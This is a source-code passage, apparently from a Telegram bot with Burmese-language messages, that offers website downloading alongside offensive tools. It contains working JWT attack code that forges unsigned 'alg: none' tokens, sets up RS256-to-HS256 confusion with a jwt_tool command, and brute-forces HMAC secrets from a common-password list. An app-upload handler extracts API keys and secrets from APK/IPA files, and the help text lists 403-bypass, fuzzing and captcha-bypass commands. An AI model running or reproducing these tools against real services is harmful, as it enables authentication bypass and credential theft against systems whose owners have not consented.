    "123456789","qwerty123","iloveyou","princess","rockyou","football",
    "!@#$%^&*","pass123","admin123","root","toor","alpine","default",
    "secret123","jwt-secret","token-secret","api-secret","app-key",
    "HS256","RS256","none","null","undefined","example",
]

def _jwt_decode_payload(token: str) -> dict:
    """Decode JWT header + payload without verification."""
    parts = token.strip().split('.')
    if len(parts) != 3:
        return {"error": "Not a valid JWT (needs 3 parts separated by '.')"}
    try:
        def _b64_decode(s: str) -> dict:
            # Correct padding: -len(s) % 4 gives 0 when already aligned
            s = s.replace('-', '+').replace('_', '/')
            s += '=' * (-len(s) % 4)
            return json.loads(_b64.b64decode(s).decode('utf-8', 'replace'))
        header  = _b64_decode(parts[0])
        payload = _b64_decode(parts[1])
        return {"header": header, "payload": payload, "signature": parts[2][:20] + "..."}
    except Exception as e:
        return {"error": str(e)}


def _jwt_none_attack(token: str) -> dict:
    """None algorithm bypass — forge unsigned token."""
    parts = token.split('.')
    if len(parts) != 3:
        return {"success": False}
    try:
        header_dec = _jwt_decode_payload(token)["header"]
        orig_alg   = header_dec.get("alg", "HS256")
        forged_header = dict(header_dec)
        forged_header["alg"] = "none"
        def _b64e(d: dict) -> str:
            return _b64.b64encode(json.dumps(d, separators=(',',':')).encode()).decode().rstrip('=').replace('+','-').replace('/','_')
        forged = f"{_b64e(forged_header)}.{parts[1]}."
        return {
            "success": True,
            "original_alg": orig_alg,
            "forged_token":  forged,
            "method": "none_alg_bypass",
            "note": "Signature removed — send with empty sig. Some servers accept this."
        }
    except Exception as e:
        return {"success": False, "error": str(e)}


def _jwt_alg_confusion(token: str) -> dict:
    """Algorithm confusion — RS256→HS256 concept (no public key needed for demo)."""
    parts = token.split('.')
    if len(parts) != 3:
        return {"success": False}
    try:
        header_dec = _jwt_decode_payload(token)["header"]
        orig_alg   = header_dec.get("alg", "HS256")
        if orig_alg == "RS256":
            confused = dict(header_dec)
            confused["alg"] = "HS256"
            def _b64e(d: dict) -> str:
                return _b64.b64encode(json.dumps(d, separators=(',',':')).encode()).decode().rstrip('=').replace('+','-').replace('/','_')
            confused_header = _b64e(confused)
            note = (
                "RS256→HS256 confusion: Change alg to HS256 then sign with public key as secret.\n"
                "Tool: python-jwt or jwt_tool.py\n"
                "CMD: python3 jwt_tool.py -X k -pk pubkey.pem <token>"
            )
            return {"success": True, "original_alg": "RS256", "target_alg": "HS256",
                    "confused_header": confused_header, "method": "alg_confusion", "note": note}
        return {"success": False, "note": f"Alg is `{orig_alg}` (RS256 only for this attack)"}
    except Exception as e:
        return {"success": False, "error": str(e)}


def _jwt_brute_force(token: str, wordlist: list = None, progress_cb=None) -> dict:
    """Brute-force JWT HMAC secret from wordlist."""
    import hmac as _hmac
    parts = token.split('.')
    if len(parts) != 3:
        return {"cracked": False, "error": "Invalid JWT"}

    target_algs = {
        "HS256": hashlib.sha256,
        "HS384": hashlib.sha384,
        "HS512": hashlib.sha512,
    }

    # Detect algorithm
    header_info = _jwt_decode_payload(token).get("header", {})
    alg = header_info.get("alg", "HS256")
    if alg not in target_algs:
        return {"cracked": False, "error": f"Algorithm `{alg}` not brute-forceable (needs HMAC)"}

    hash_fn   = target_algs[alg]
    msg_bytes = f"{parts[0]}.{parts[1]}".encode()

    # Decode target signature
    sig_pad = parts[2].replace('-', '+').replace('_', '/')
    sig_pad += '=' * (-len(sig_pad) % 4)
    try:
        target_sig = _b64.b64decode(sig_pad)
    except Exception:
        return {"cracked": False, "error": "Cannot decode signature"}

    wl = wordlist or _JWT_COMMON_SECRETS
    total = len(wl)

    for i, secret in enumerate(wl):
        if progress_cb and i % 50 == 0:
            progress_cb(f"🔑 Brute-force: `{i}/{total}` tried")
        try:
            computed = _hmac.HMAC(secret.encode(), msg_bytes, hash_fn).digest()
            if computed == target_sig:
                return {"cracked": True, "secret": secret, "alg": alg, "tried": i + 1}
        except Exception:
            continue

    return {"cracked": False, "tried": total, "alg": alg}


async def cmd_jwtattack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/jwtattack <token> — Decode, attack, and crack JWT tokens"""
    if not await check_force_join(update, context):
        return

    if not context.args:
        await update.effective_message.reply_text(
            "📌 *Usage:* `/jwtattack <token>`\n\n"
            "🎟️ *JWT Attack Phases:*\n\n"
            "① *Decode* — Header + Payload reveal\n"
            "   Algorithm, expiry, user roles, claims\n\n"
            "② *None Algorithm Bypass*\n"
            "   `alg: none` — unsigned token forge\n\n"
            "③ *Algorithm Confusion*\n"
            "   RS256 → HS256 confusion attack\n\n"
            "④ *Secret Key Brute-force*\n"
            f"   `{len(_JWT_COMMON_SECRETS)}` common secrets + dictionary\n\n"
            "💡 `/extract <url>` နဲ့ token ရှာပြီး ဒီမှာ paste ပါ",
            parse_mode='Markdown'
        )
        return

    uid = update.effective_user.id
    allowed, wait = check_rate_limit(uid)
    if not allowed:
        await update.effective_message.reply_text(f"⏳ `{wait}s` စောင့်ပါ", parse_mode='Markdown')
        return

    token = context.args[0].strip()

    # URL pass လုပ်မိရင် ကောင်းကောင်း error ပြ
    if token.startswith('http://') or token.startswith('https://'):
        await update.effective_message.reply_text(
            "❌ *URL မဟုတ်ဘဲ JWT Token ထည့်ပါ*\n\n"
            "JWT format: `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.xxxxx`\n\n"
            "💡 Token ကိုရှာဖို့ `/extract <url>` သုံးနိုင်သည်",
            parse_mode='Markdown'
        )
        return

    # Basic JWT format check (3 parts, each part is base64url)
    if token.count('.') != 2:
        await update.effective_message.reply_text(
            "❌ Valid JWT မဟုတ်ပါ\n"
            "JWT format: `xxxxx.yyyyy.zzzzz` (dot 3 ပိုင်း ပါရမည်)",
            parse_mode='Markdown'
        )
        return

    parts = token.split('.')
    for i, part in enumerate(parts[:2]):
        if len(part) < 4:
            await update.effective_message.reply_text(
                f"❌ JWT part {i+1} တိုလွန်းနေသည် — Valid token ထည့်ပါ",
                parse_mode='Markdown'
            )
            return

    msg = await update.effective_message.reply_text(
        "🎟️ *JWT Attacker Running...*\n\n"
        "① Decoding...\n② None attack...\n③ Alg confusion...\n④ Brute-forcing...\n⏳",
        parse_mode='Markdown'
    )

    # ── Phase 1: Decode ──────────────────────────
    decoded = _jwt_decode_payload(token)
    if "error" in decoded:
        await msg.edit_text(f"❌ Decode error: `{decoded['error']}`", parse_mode='Markdown')
        return

    header  = decoded.get("header", {})
    payload = decoded.get("payload", {})
    alg     = header.get("alg", "unknown")

    # Format payload nicely
    def _fmt_payload(p: dict) -> str:
        lines = []
        important_keys = ['sub','iss','aud','exp','iat','nbf','role','roles',
                          'user_id','uid','email','username','admin','scope',
                          'permissions','type','jti']
        for k in important_keys:
            if k in p:
                v = p[k]
                if k in ('exp','iat','nbf') and isinstance(v, int):
                    try:
                        from datetime import datetime as _dt
                        v = f"{v} ({_dt.utcfromtimestamp(v).strftime('%Y-%m-%d %H:%M UTC')})"
                    except Exception:
                        pass
                lines.append(f"  `{k}`: `{str(v)[:80]}`")
        remaining = {k: v for k, v in p.items() if k not in important_keys}
        for k, v in list(remaining.items())[:10]:
            lines.append(f"  `{k}`: `{str(v)[:60]}`")
        return "\n".join(lines) or "  (empty)"

    payload_str = _fmt_payload(payload)

    # ── Phase 2: None attack ─────────────────────
    none_res = _jwt_none_attack(token)

    # ── Phase 3: Alg confusion ───────────────────
    alg_res = _jwt_alg_confusion(token)

    # ── Phase 4: Brute-force (in thread) ─────────
    progress_q = []

    async def _prog():
        while True:
            await asyncio.sleep(2)
            if progress_q:
                txt = progress_q[-1]; progress_q.clear()
                try:
                    await msg.edit_text(
                        f"🎟️ *JWT Attacker*\n\n🔑 {txt}", parse_mode='Markdown')
                except Exception:
                    pass

    prog = asyncio.create_task(_prog())
    try:
        bf_res = await asyncio.to_thread(
            _jwt_brute_force, token, None, lambda t: progress_q.append(t)
        )
    except Exception as e:
        bf_res = {"cracked": False, "error": str(e)}
    finally:
        prog.cancel()

    # ── Build report ─────────────────────────────
    lines = [
        "🎟️ *JWT Attack Report*",
        "━━━━━━━━━━━━━━━━━━━━",
        "",
        f"*① Decoded Token:*",
        f"  Algorithm: `{alg}`",
        f"  Header: `{json.dumps(header, separators=(',',':'))[:100]}`",
        f"",
        f"*📋 Payload:*",
        payload_str,
        "",
    ]

    # None attack result
    lines.append("*② None Algorithm Bypass:*")
    if none_res.get("success"):
        forged = none_res['forged_token']
        lines.append(f"  ✅ *VULNERABLE — unsigned token forged!*")
        lines.append(f"  Original alg: `{none_res['original_alg']}`")
        lines.append(f"  Forged token (truncated):\n  `{forged[:80]}...`")
        lines.append(f"  _{none_res.get('note','')}_")
    else:
        lines.append(f"  ⚪ Not applicable or failed")
    lines.append("")

    # Alg confusion result
    lines.append("*③ Algorithm Confusion:*")
    if alg_res.get("success"):
        lines.append(f"  🟠 RS256 → HS256 confusion possible!")
        lines.append(f"  _{alg_res.get('note','')[:150]}_")
    else:
        lines.append(f"  ⚪ {alg_res.get('note', 'Not applicable')}")
    lines.append("")

    # Brute-force result
    lines.append("*④ Secret Key Brute-force:*")
    if bf_res.get("cracked"):
        secret = bf_res['secret']
        lines.append(f"  🔴 *SECRET FOUND!*")
        lines.append(f"  Key: `{secret}`")
        lines.append(f"  Algorithm: `{bf_res.get('alg','?')}`")
        lines.append(f"  Tried: `{bf_res.get('tried',0)}` passwords")
    elif "error" in bf_res:
        lines.append(f"  ⚪ `{bf_res['error']}`")
    else:
        lines.append(f"  ✅ Not cracked (`{bf_res.get('tried',0)}` common secrets tried)")
        lines.append("  _Custom wordlist ဖြင့် ထပ်ကြိုးစားနိုင်သည်_")
    lines.append("")
    lines.append("━━━━━━━━━━━━━━━━━━")
    lines.append("⚠️ _Authorized security research only_")

    report = "\n".join(lines)
    try:
        if len(report) <= 4000:
            await msg.edit_text(report, parse_mode='Markdown')
        else:
            await msg.edit_text(report[:4000], parse_mode='Markdown')
    except Exception:
        await update.effective_message.reply_text(report[:4000], parse_mode='Markdown')

    # Export full JSON report
    import io
    full_report = {
        "token": token,
        "decoded": decoded,
        "none_attack": none_res,
        "alg_confusion": alg_res,
        "brute_force": bf_res,
        "analyzed_at": datetime.now().isoformat(),
    }
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    report_buf = io.BytesIO(json.dumps(full_report, indent=2, default=str).encode())
    try:
        await context.bot.send_document(
            chat_id=update.effective_chat.id,
            document=report_buf,
            filename=f"jwt_report_{ts}.json",
            caption="🎟️ *JWT Full Report* — JSON export",
            parse_mode='Markdown'
        )
    except Exception as e:
        logger.warning("JWT export error: %s", e)


# ══════════════════════════════════════════════════
# 🤖  BOT — USER COMMANDS
# ══════════════════════════════════════════════════


async def cmd_mystats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/mystats — Detailed personal statistics"""
    uid = update.effective_user.id
    async with db_lock:
        db = _load_db_sync()
        u  = get_user(db, uid, update.effective_user.first_name)
        reset_daily(u)
        _save_db_sync(db)

    lim      = get_limit(db, u)
    dls      = u.get("downloads", [])
    total_mb = sum(d.get("size_mb", 0) for d in dls)
    success  = sum(1 for d in dls if d.get("status") == "success")
    failed   = len(dls) - success

    bar = pbar(u["count_today"], lim if lim > 0 else max(u["count_today"], 1))

    await update.effective_message.reply_text(
        "📊 *My Statistics*\n\n"
        "👤 *%s*\n"
        "🆔 `%d`\n\n"
        "📅 *Today:*\n"
        "`%s`\n"
        "Used: `%d` / `%s`\n\n"
        "📦 *All Time:*\n"
        "Downloads: `%d` total\n"
        "✅ Success: `%d`  ❌ Failed: `%d`\n"
        "💾 Data: `%.1f MB`" % (
            u["name"], uid,
            bar, u["count_today"], "∞" if lim == 0 else str(lim),
            u["total_downloads"], success, failed, total_mb,
        ),
        parse_mode="Markdown"
    )





async def handle_app_upload(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    User က APK/IPA/ZIP/JAR upload လုပ်ရင် auto-detect ပြီး analyze လုပ်
    """
    doc = update.message.document
    if not doc:
        return

    uid   = update.effective_user.id
    uname = update.effective_user.first_name or "User"

    # ── Force join check ─────────────────────────
    if not await check_force_join(update, context):
        return

    # ── File type check ──────────────────────────
    fname    = doc.file_name or ""
    ext      = os.path.splitext(fname.lower())[1]
    fsize_mb = doc.file_size / 1024 / 1024 if doc.file_size else 0

    if ext not in _APP_EXTS:
        # Not an app file — ignore silently
        return

    # ── Size limit ───────────────────────────────
    if fsize_mb > APP_MAX_MB:
        await update.message.reply_text(
            f"⚠️ File ကြီးလွန်းတယ် (`{fsize_mb:.1f}MB`)\n"
            f"📏 Max: `{APP_MAX_MB}MB`",
            parse_mode='Markdown'
        )
        return

    # ── Rate limit ───────────────────────────────
    allowed, wait = check_rate_limit(uid)
    if not allowed:
        await update.message.reply_text(f"⏱️ `{wait}s` စောင့်ပါ", parse_mode='Markdown')
        return

    file_type = _APP_EXTS.get(ext, ext.upper())
    msg = await update.message.reply_text(
        f"📱 *{file_type} Detected!*\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📄 `{fname}`\n"
        f"💾 `{fsize_mb:.1f} MB`\n\n"
        f"⬇️ Downloading from Telegram...",
        parse_mode='Markdown'
    )

    # ── Download file from Telegram ──────────────
    work_dir  = os.path.join(APP_ANALYZE_DIR, str(uid))
    os.makedirs(work_dir, exist_ok=True)
    safe_name = re.sub(r'[^\w\.\-]', '_', fname)
    save_path = os.path.join(work_dir, safe_name)

    try:
        tg_file = await context.bot.get_file(doc.file_id)
        await tg_file.download_to_drive(save_path)
    except Exception as e:
        await msg.edit_text(f"❌ Download error: `{type(e).__name__}`", parse_mode='Markdown')
        return

    # ── Save path for /appassets command ─────────
    async with db_lock:
        db2 = _load_db_sync()
        u2  = get_user(db2, uid, uname)
        u2["last_uploaded_app"] = save_path
        _save_db_sync(db2)

    await msg.edit_text(
        f"📱 *{file_type} — `{fname}`*\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ Downloaded `{fsize_mb:.1f}MB`\n\n"
        f"🔍 Phase 1: Text/Source scanning...\n"
        f"📦 Phase 2: Binary string extraction...\n"
        f"🔑 Phase 3: Secret/key detection...\n\n"
        f"⏳ Analyzing...",
        parse_mode='Markdown'
    )

    # ── Progress tracking ─────────────────────────
    prog_q = []
    async def _prog_loop():
        while True:
            await asyncio.sleep(3)
            if prog_q:
                txt = prog_q[-1]; prog_q.clear()
                try:
                    await msg.edit_text(
                        f"📱 *Analyzing `{fname}`*\n\n{txt}",
                        parse_mode='Markdown'
                    )
                except Exception:
                    pass

    prog_task = asyncio.create_task(_prog_loop())

    try:
        result = await asyncio.to_thread(
            analyze_app_file, save_path, lambda t: prog_q.append(t)
        )
    except Exception as e:
        prog_task.cancel()
        await msg.edit_text(f"❌ Analysis error: `{type(e).__name__}`\n`{str(e)[:100]}`",
                            parse_mode='Markdown')
        try: os.remove(save_path)
        except: pass
        return
    finally:
        prog_task.cancel()

    # ── Cleanup downloaded file ───────────────────
    try:
        os.remove(save_path)
    except Exception:
        pass

    # ══ Build result report ═══════════════════════
    app_info = result.get("app_info", {})
    urls     = result.get("urls", [])
    api_paths= result.get("api_paths", [])
    ws_urls  = result.get("ws_urls", [])
    secrets  = result.get("secrets", {})
    src_files= result.get("source_files", [])
    stats    = result.get("stats", {})
    errors   = result.get("errors", [])

    # ── Platform badge ────────────────────────────
    platform = app_info.get("platform", "")
    plat_icon = "🤖" if platform == "Android" else ("🍎" if platform == "iOS" else "📦")

    lines = [
        f"📱 *App Analysis — `{fname}`*",
        f"━━━━━━━━━━━━━━━━━━━━",
        f"{plat_icon} `{result['file_type']}` | 💾 `{result['file_size_mb']}MB`",
        f"📂 Files: `{stats.get('total_files',0)}` | Scanned: `{stats.get('text_files_scanned',0)}`",
        f"🌐 URLs: `{stats.get('unique_urls',0)}` | 🛤 API Paths: `{stats.get('api_paths',0)}`",
        f"🔌 WebSocket: `{stats.get('ws_urls',0)}` | 🔑 Secret types: `{stats.get('secret_types',0)}`",
        "",
    ]

    # App Info
    if app_info:
        lines.append(f"*{'🤖 Android' if platform == 'Android' else '🍎 iOS'} App Info:*")
        pkg = app_info.get("package") or app_info.get("bundle_id", "")
        if pkg:
            lines.append(f"  📦 `{pkg}`")
        perms = app_info.get("permissions", [])[:8]
        if perms:
            lines.append(f"  🔐 Permissions: `{', '.join(perms[:5])}`{'...' if len(perms)>5 else ''}")
        url_schemes = app_info.get("url_schemes", [])
        if url_schemes:
            lines.append(f"  🔗 URL Schemes: `{'`, `'.join(url_schemes[:4])}`")
        # Meta-data with potential API keys
        meta = app_info.get("meta_data", {})
        interesting_meta = {k: v for k, v in meta.items()
                           if any(kw in k.lower() for kw in
                                  ['api', 'key', 'secret', 'token', 'firebase',
                                   'google', 'facebook', 'stripe', 'url', 'host'])}
        if interesting_meta:
            lines.append(f"  🗝 Meta-data keys ({len(interesting_meta)}):")
            for k, v in list(interesting_meta.items())[:5]:
                lines.append(f"     • `{k}` = `{v[:40]}`")
        # iOS plist keys
        plist_keys = app_info.get("keys", {})
        if plist_keys:
            lines.append(f"  🗝 Config keys ({len(plist_keys)}):")
            for k, v in list(plist_keys.items())[:5]:
                lines.append(f"     • `{k}` = `{v[:40]}`")
        lines.append("")

    # Secrets found
    if secrets:
        lines.append(f"*🔑 Potential Secrets Found ({len(secrets)} types):*")
        for name, count in sorted(secrets.items(), key=lambda x: -x[1]):
            risk = "🔴" if name in ('AWS Key', 'AWS Secret', 'Private Key', 'Stripe Key',
                                     'Hardcoded Pass', 'JWT Token') else "🟡"
            lines.append(f"  {risk} `{name}` × {count}")
        lines.append("")

    # API paths
    if api_paths:
        lines.append(f"*🛤 API Paths ({len(api_paths)}):*")
        for p in api_paths[:15]:
            lines.append(f"  🟢 `{p}`")
        if len(api_paths) > 15:
            lines.append(f"  _...and {len(api_paths)-15} more in JSON report_")
        lines.append("")

    # Full URLs (top domains)
    if urls:
        # Group by domain
        domain_map = {}
        for u in urls:
            try:
                d = urlparse(u).netloc
                domain_map.setdefault(d, []).append(u)
            except Exception:
                pass
        lines.append(f"*🌐 Hosts Found ({len(domain_map)} unique):*")
        for domain, durls in sorted(domain_map.items(), key=lambda x: -len(x[1]))[:10]:
            lines.append(f"  🔵 `{domain}` ({len(durls)} URLs)")
        lines.append("")

    # WebSocket
    if ws_urls:
        lines.append(f"*🔌 WebSocket URLs ({len(ws_urls)}):*")
        for w in ws_urls[:5]:
            lines.append(f"  🟣 `{w[:80]}`")
        lines.append("")

    # Top source files
    if src_files:
        lines.append(f"*📄 Hot Source Files ({len(src_files)}):*")
        for sf in src_files[:8]:
            fname_short = sf["file"].split("/")[-1]
            tags = []
            if sf["urls"] > 0:   tags.append(f"{sf['urls']} URLs")
            if sf["secrets"]:    tags.append(f"🔑 {','.join(sf['secrets'][:2])}")
            lines.append(f"  📝 `{fname_short}` — {' | '.join(tags)}")
        lines.append("")

    if errors:
        lines.append(f"⚠️ _Errors: {len(errors)}_")

    lines.append("⚠️ _Passive analysis only — no exploitation_")

    report_text = "\n".join(lines)

    # ── Send text report ──────────────────────────
    try:
        if len(report_text) <= 4000:
            await msg.edit_text(report_text, parse_mode='Markdown')
        else:
            await msg.edit_text(report_text[:4000], parse_mode='Markdown')
            await update.message.reply_text(report_text[4000:8000], parse_mode='Markdown')
    except Exception:
        await update.message.reply_text(report_text[:4000], parse_mode='Markdown')

    # ── Export full JSON report ───────────────────
    try:
        safe_fname = re.sub(r'[^\w\-]', '_', os.path.splitext(fname)[0])
        ts         = datetime.now().strftime("%Y%m%d_%H%M%S")
        json_path  = os.path.join(APP_ANALYZE_DIR, f"app_{safe_fname}_{ts}.json")

        export = {
            "filename":    fname,
            "file_type":   result["file_type"],
            "file_size_mb":result["file_size_mb"],
            "analyzed_at": datetime.now().isoformat(),
            "app_info":    app_info,
            "stats":       stats,
            "api_paths":   api_paths,
            "urls":        urls,
            "ws_urls":     ws_urls,
            "secrets_found": {k: f"×{v}" for k, v in secrets.items()},
            "source_files":  src_files,
            "errors":        errors[:20],
        }
        with open(json_path, 'w', encoding='utf-8') as jf:
            json.dump(export, jf, ensure_ascii=False, indent=2)

        cap = (
            f"📦 *App Analysis Report*\n"
            f"📱 `{fname}`\n"
            f"🌐 `{stats.get('unique_urls',0)}` URLs | "
            f"🛤 `{stats.get('api_paths',0)}` API paths | "
            f"🔑 `{stats.get('secret_types',0)}` secret types"
        )
        with open(json_path, 'rb') as jf:
            await context.bot.send_document(
                chat_id=update.effective_chat.id,
                document=jf,
                filename=f"app_{safe_fname}_{ts}.json",
                caption=cap,
                parse_mode='Markdown'
            )
        os.remove(json_path)

    except Exception as e:
        logger.warning("App JSON export error: %s", e)



async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    uname = update.effective_user.first_name or "User"
    async with db_lock:
        db2 = _load_db_sync()
        get_user(db2, uid, uname)
        _save_db_sync(db2)

    js_status   = "✅ JS Ready" if PUPPETEER_OK else "⚠️ JS Off"
    adm_line     = "\n\n🔧 *Admin Panel:* /admin" if uid in ADMIN_IDS else ""

    await update.effective_message.reply_text(
        f"👋 *မင်္ဂလာပါ, {uname}!*\n"
        f"🌐 *Website Downloader Bot v17.0*\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"📥 *Download Commands:*\n"
        f"  `/download <url>` — Single page\n"
        f"  `/fullsite <url>` — Full website\n"
        f"  `/jsdownload <url>` — JS/React site _{js_status}_\n"
        f"  `/resume <url>` — Download ဆက်လုပ်ရန်\n"
        f"  `/cancel` — Download ရပ်ရန်\n\n"
        f"🔍 *Tools:*\n"
        f"  `/vuln <url>` — Security scan\n"
        f"  `/api <url>` — API discovery\n"
        f"  `/tech <url>` — Tech stack fingerprint\n"
        f"  `/extract <url>` — Secret/key scanner\n"
        f"  `/subdomains <domain>` — Subdomain enumeration\n"
        f"  `/bypass403 <url>` — 403 bypass tester\n"
        f"  `/fuzz <url>` — Path & param fuzzer\n"
        f"  `/monitor` — Change alert monitor\n"
        f"  `/smartfuzz <url>` — 🗂️ Context-aware smart fuzzer\n"
        f"  `/antibot <url>` — 🤖 Anti-bot / Captcha bypass\n"
        f"  `/jwtattack <token>` — 🎟️ JWT decode & crack\n\n"
        f"📱 *App Analyzer:*\n"
        f"  APK / IPA / ZIP / JAR upload လုပ်ပါ\n"
        f"  → Auto API + Secret extraction\n\n"
        f"📊 *Account:*\n"
        f"  `/status` — Usage ကြည့်ရန်\n"
        f"  `/history` — Download history\n"
        f"  `/mystats` — Detailed stats\n\n"
        f"🔒 SSRF Protected{adm_line}\n\n"
        f"❓ /help — Commands အကူအညီ",
        parse_mode='Markdown'
    )


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid     = update.effective_user.id
    is_adm  = uid in ADMIN_IDS
    js_st    = "✅ Ready" if PUPPETEER_OK else "❌ `npm install puppeteer`"
    base = (
        "📖 *Commands Guide — v17.0*\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"

        "📥 *Website Download*\n"
        "  `/download <url>`\n"
        "   └ Single page HTML + assets\n\n"
        "  `/fullsite <url>`\n"
        "   └ Website အပြည့် (sitemap scan ပါ)\n\n"
        "  `/jsdownload <url>`\n"
        "   └ React/Vue/Angular JS sites\n"
        "   └ Status: " + js_st + "\n\n"
        "  `/jsfullsite <url>`\n"
        "   └ JS + Full crawl ပေါင်းစပ်\n\n"
        "  `/resume <url>`\n"
        "   └ ကျသွားလျှင် ဆက်လုပ်ရန်\n\n"

        "📱 *App Analyzer (Upload File):*\n"
        "  APK / IPA / ZIP / JAR / AAB / JAR\n"
        "   └ Chat ထဲ file drop ရုံသာ\n"
        "   └ API endpoints + Secrets + Hosts\n"
        "   └ AndroidManifest / Info.plist parse\n"
        "   └ JSON report auto-export\n"
        f"   └ Max size: `{APP_MAX_MB}MB`\n\n"
        "🔍 *Scan & Discovery*\n"
        "  `/vuln <url>` — Security vulnerability scan\n"
        "  `/api <url>` — API endpoint discovery\n"
        "  `/tech <url>` — Tech stack fingerprinter\n"
        "  `/extract <url>` — Secret/API key scanner (JS bundles)\n\n"
        "🔓 *Advanced Recon*\n"
        "  `/subdomains <domain>` — Subdomain enum (crt.sh + brute-force)\n"
        "  `/bypass403 <url>` — 403 bypass (50+ techniques)\n"
        "  `/fuzz <url> [paths|params]` — HTTP path & param fuzzer\n\n"
        "🔔 *Monitoring*\n"
        "  `/monitor add <url> [min] [label]` — Alert on page change\n"
        "  `/monitor list|del|clear` — Manage monitors\n\n"

        "📊 *My Account*\n"
        "  `/status` — Daily limit + usage\n"
        "  `/history` — Download log (last 10)\n"
        "  `/mystats` — Total stats\n\n"

        "💡 *Tips:*\n"
        "  • 50MB+ ဆိုရင် auto split လုပ်ပြီး ပို့ပေးမယ်\n"
        "  • JS site error ဖြစ်ရင် `/jsdownload` သုံးပါ\n"
        "  • Download ကျရင် `/resume` နဲ့ ဆက်နိုင်တယ်\n"
        "  • 🔒 SSRF + Path traversal protected"
    )

    admin_section = (
        "\n\n👑 *Admin Commands:*\n"
        "  `/admin` — Admin panel\n"
        "  `/ban` `/unban` `/setlimit` `/userinfo`\n"
        "  `/broadcast` `/allusers` `/setpages` `/setassets`\n\n"
            )

    await update.effective_message.reply_text(
        base + (admin_section if is_adm else ""),
        parse_mode='Markdown'
    )

async def cmd_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    async with db_lock:
        db = _load_db_sync()
        u  = get_user(db, update.effective_user.id, update.effective_user.first_name)
        reset_daily(u)
        _save_db_sync(db)
    lim  = get_limit(db, u)
    used = u["count_today"]
    bar  = pbar(used, lim if lim > 0 else max(used, 1))
    await update.effective_message.reply_text(
        f"📊 *Status*\n\n👤 {u['name']}\n"
        f"🚫 Banned: {'Yes ❌' if u['banned'] else 'No ✅'}\n\n"
        f"📅 Today:\n`{bar}`\n"
        f"Used: `{used}` / `{'∞' if lim==0 else lim}`\n"
        f"📦 Total: `{u['total_downloads']}`",
        parse_mode='Markdown'
    )

async def cmd_history(update: Update, context: ContextTypes.DEFAULT_TYPE):
    async with db_lock:
        db = _load_db_sync()
        u  = get_user(db, update.effective_user.id)
    dls = u.get("downloads",[])[-10:]
    if not dls:
        await update.effective_message.reply_text("📭 History မရှိသေးပါ"); return
    lines = ["📜 *Download History*\n"]
    for d in reversed(dls):
        icon = {"success":"✅","too_large":"⚠️"}.get(d["status"],"❌")
        lines.append(f"{icon} `{d['url'][:45]}`\n   {d['time']} | {d['size_mb']}MB")
    await update.effective_message.reply_text("\n".join(lines), parse_mode='Markdown')


# ── Core download runner ──────────────────────────

async def _run_download(
    update: Update, context: ContextTypes.DEFAULT_TYPE,
    url: str, full_site: bool, use_js: bool,
    resume_mode: bool = False
):
    uid   = update.effective_user.id
    uname = update.effective_user.first_name

    # ── Rate limit check ──────────────────────────
    if not resume_mode:
        allowed, wait_sec = check_rate_limit(uid)
        if not allowed:
            await update.effective_message.reply_text(
                f"⏱️ နည်းနည်းစောင့်ပါ — `{wait_sec}` seconds ကျန်သေးတယ်",
                parse_mode='Markdown'
            )
            return

    # ── SSRF pre-check ────────────────────────────
    safe_ok, reason = is_safe_url(url)
    if not safe_ok:
        await update.effective_message.reply_text(
            f"🚫 URL ကို download လုပ်ခွင့်မပြုပါ\n`{reason}`",
            parse_mode='Markdown'
        )
        return

    # ── DB checks (with lock) ─────────────────────
    async with db_lock:
        db = _load_db_sync()
        u  = get_user(db, uid, uname)
        reset_daily(u)

        if u["banned"]:
            _save_db_sync(db)
            await update.effective_message.reply_text("🚫 Ban ထားပါတယ်"); return
        if not db["settings"]["bot_enabled"] and uid not in ADMIN_IDS:
            _save_db_sync(db)
            await update.effective_message.reply_text("🔴 Bot ယာယီပိတ်ထားပါတယ်"); return
        if not resume_mode and not can_download(db, u):
            lim = get_limit(db, u)
            _save_db_sync(db)
            await update.effective_message.reply_text(f"⛔ Daily limit ({lim}) ပြည့်ပါပြီ"); return
        _save_db_sync(db)

    mode_txt = ("🌐 Full" if full_site else "📄 Single") + (" ⚡JS" if use_js else "")
    cancel_kb = InlineKeyboardMarkup([[
        InlineKeyboardButton("🛑 ရပ်မည်", callback_data=f"cancel_dl_{uid}")
    ]])
    msg = await update.effective_message.reply_text(
        f"⏳ *Download စနေပါတယ်{'(Resume)' if resume_mode else ''}...*\n"
        f"🔗 `{sanitize_log_url(url)}`\n📋 {mode_txt}\n\n"
        f"`{'░'*18}`  0%",
        parse_mode='Markdown',
        reply_markup=cancel_kb
    )

    last = {'t': ''}
    def sync_cb(text): last['t'] = text

    # ── Cancel flag — /cancel command ───────────────
    cancel_event = asyncio.Event()
    _cancel_flags[uid] = cancel_event

    async def progress_loop():
        while True:
            await asyncio.sleep(2.5)
            if cancel_event.is_set():
                return
            if last['t']:
                try:
                    await msg.edit_text(
                        f"⏳ *Download နေဆဲ...*\n🔗 `{sanitize_log_url(url)}`\n\n{last['t']}\n\n"
                        f"_/stop ဆိုလည်း ရပ်လို့ရပါတယ်_",
                        parse_mode='Markdown',
                        reply_markup=cancel_kb
                    )
                except RetryAfter as e:
                    await asyncio.sleep(e.retry_after + 1)
                except BadRequest:
                    pass

    prog = asyncio.create_task(progress_loop())

    async with download_semaphore:
        # Check cancel before starting heavy work
        if cancel_event.is_set():
            prog.cancel()
            _cancel_flags.pop(uid, None)
            await msg.edit_text("🛑 Download cancelled")
            return
        try:
            async with db_lock:
                db2 = _load_db_sync()
            mp = db2["settings"]["max_pages"]
            ma = db2["settings"]["max_assets"]

            # ── AI: hidden paths ရှာပြီး seed URLs ထပ်ထည့် ──
            ai_paths = []
            if GEMINI_AVAILABLE and full_site:
                try:
                    await msg.edit_text(
